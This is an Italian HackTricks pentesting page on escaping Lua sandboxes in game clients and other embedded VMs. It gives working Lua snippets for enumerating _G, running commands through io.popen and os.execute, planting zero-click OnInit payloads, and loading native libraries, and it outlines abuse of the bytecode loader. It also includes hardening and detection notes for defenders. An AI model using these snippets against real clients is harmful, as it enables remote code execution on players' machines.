# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Eludere le sandbox Lua (VM incorporate, client di gioco)

{{#include ../../../banners/hacktricks-training.md}}

Questa pagina raccoglie tecniche pratiche per enumerare e aggirare le «sandbox» Lua incorporate nelle applicazioni (in particolare client di gioco, plugin o motori di scripting in-app). Molti motori espongono un ambiente Lua limitato, ma lasciano accessibili potenti variabili globali che consentono l'esecuzione arbitraria di comandi o persino la corruzione della memoria nativa quando sono esposti i caricatori di bytecode.

Concetti chiave:
- Considera la VM come un ambiente sconosciuto: enumera _G e individua le primitive pericolose accessibili.
- Quando stdout/print è bloccato, sfrutta qualsiasi canale UI/IPC nella VM come destinazione di output per osservare i risultati.
- Se io/os è esposto, spesso hai a disposizione l'esecuzione diretta di comandi (io.popen, os.execute).
- Se load/loadstring/loadfile sono esposti, l'esecuzione di bytecode Lua appositamente creato può compromettere la sicurezza della memoria in alcune versioni (i verificatori delle versioni ≤5.1 possono essere aggirati; in 5.2 il verificatore è stato rimosso), consentendo exploit avanzati.

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>Enumerare l'ambiente isolato

- Scarica il contenuto dell'ambiente globale per catalogare le tabelle e le funzioni accessibili:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- Se print() non è disponibile, riutilizza i canali nella VM. Esempio tratto da una VM di script per le abitazioni in un MMO, in cui l'output in chat funziona solo dopo una chiamata audio; il codice seguente crea una funzione di output affidabile:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

Adatta questo schema al tuo obiettivo: qualsiasi casella di testo, notifica toast, logger o callback UI che accetta stringhe può fungere da stdout per la ricognizione.

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>Esecuzione diretta di comandi se io/os è esposto

Se la sandbox espone ancora le librerie standard io o os, probabilmente puoi eseguire comandi immediatamente:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- L'esecuzione avviene all'interno del processo client; molti livelli anti-cheat/anti-debug che bloccano i debugger esterni non impediscono la creazione di processi nella VM.
- Controlla anche: package.loadlib (caricamento arbitrario di DLL/.so), require con moduli nativi, ffi di LuaJIT (se presente) e la libreria debug (può elevare i privilegi all'interno della VM).

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>Trigger zero-click tramite callback di esecuzione automatica

Se l'applicazione host invia script ai client e la VM espone hook di esecuzione automatica (ad es. OnInit/OnLoad/OnEnter), inserisci lì il tuo payload per compromettere il client senza interazione non appena viene caricato lo script:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

Qualsiasi callback equivalente (OnLoad, OnEnter, ecc.) consente di generalizzare questa tecnica quando gli script vengono trasmessi ed eseguiti automaticamente sul client.

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>Primitive pericolose da cercare durante la ricognizione

Durante l'enumerazione di _G, cerca in particolare:
- io, os: io.popen, os.execute, I/O su file, accesso all'ambiente.
- load, loadstring, loadfile, dofile: eseguono codice sorgente o bytecode; consentono di caricare bytecode non attendibile.
- package, package.loadlib, require: caricamento dinamico di librerie e moduli disponibili.
- debug: setfenv/getfenv (≤5.1), getupvalue/setupvalue, getinfo e hook.
- Solo LuaJIT: ffi.cdef, ffi.load per chiamare direttamente il codice nativo.

Esempi minimi di utilizzo (se accessibili):

L’API del loader di Lua è cambiata tra le versioni: in Lua 5.1, `load` legge da una funzione reader e `loadstring` da una stringa; `load` di Lua 5.2 accetta una stringa o una funzione reader, mentre `loadstring` è deprecato perché equivalente.<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>Escalation facoltativa: abuso dei loader di bytecode Lua

Quando load/loadstring/loadfile sono accessibili, ma io/os sono limitati, l’esecuzione di bytecode Lua appositamente creato può consentire la divulgazione e la corruzione della memoria. Fatti principali:
- Lua ≤ 5.1 includeva un verificatore di bytecode con vulnerabilità note.<sup>[[4]](#references)</sup>
- Lua 5.2 ha rimosso completamente il verificatore (posizione ufficiale: le applicazioni dovrebbero semplicemente rifiutare i chunk precompilati), ampliando la superficie di attacco se il caricamento del bytecode non è vietato.<sup>[[2]](#references)[[3]](#references)</sup>
- In genere il flusso è: divulgare puntatori tramite output interno alla VM, creare bytecode che generi confusioni di tipo (ad esempio attorno a FORLOOP o ad altri opcode), quindi passare a primitive di lettura/scrittura arbitrarie o all’esecuzione di codice nativo.<sup>[[2]](#references)[[4]](#references)</sup>

Questo percorso dipende dal motore e dalla versione e richiede reverse engineering. Per approfondimenti, primitive di exploit e gadget di esempio nei giochi, consulta i riferimenti.

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>Note sul rilevamento e sulla protezione (per i difensori)

- Lato server: rifiutare o riscrivere gli script degli utenti; consentire solo API sicure in una allowlist; rimuovere o associare a valori vuoti io, os, load/loadstring/loadfile/dofile, package.loadlib, debug, ffi.
- Lato client: eseguire Lua con un _ENV minimo, vietare il caricamento di bytecode, reintrodurre un verificatore rigoroso del bytecode o controlli delle firme e bloccare la creazione di processi dal processo client.
- Telemetria: generare un avviso se gameclient crea un processo figlio poco dopo il caricamento di uno script; correlare l’evento con quelli di interfaccia, chat e script.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [This House is Haunted: un RCE vecchio di dieci anni nel client di AION (con VM Lua per l’housing)](https://appsec.space/posts/aion-housing-exploit/)
- [2] [Analisi del bytecode: alla scoperta delle falle di sicurezza di Lua in Factorio](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l (2009): discussione sull’eliminazione del verificatore di bytecode](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Sfruttare il bytecode di Lua 5.1 (gist con note e bypass del verificatore)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Manuale di riferimento di Lua 5.1](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Manuale di riferimento di Lua 5.2](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
